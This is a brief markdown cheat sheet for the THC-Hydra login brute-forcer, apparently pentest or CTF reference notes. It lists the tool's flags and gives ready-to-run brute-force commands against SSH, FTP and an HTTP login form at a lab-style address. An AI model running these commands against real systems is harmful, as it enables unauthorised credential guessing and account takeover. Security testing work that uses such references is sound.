# Hydra (THC-Hydra)

- **Official Link**: https://github.com/vanhauser-thc/thc-hydra
- **Category**: Network Login Brute-Forcer
- **Install**: `sudo apt install hydra`

## Key Flags
- `-l <user>` / `-L <userlist>`: Single username or wordlist
- `-p <pass>` / `-P <passlist>`: Single password or wordlist
- `-t <num>`: Number of parallel threads (default 16)
- `-V`: Verbose (show each attempt)
- `-f`: Exit after first valid credential

## Practical Examples
```bash
# 1. SSH brute-force
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://10.10.10.10 -t 4

# 2. FTP brute-force with user & pass lists
hydra -L users.txt -P passwords.txt ftp://10.10.10.10 -f

# 3. HTTP POST form brute-force
hydra -l admin -P rockyou.txt 10.10.10.10 http-post-form "/login.php:user=^USER^&pass=^PASS^:Invalid credentials"
```
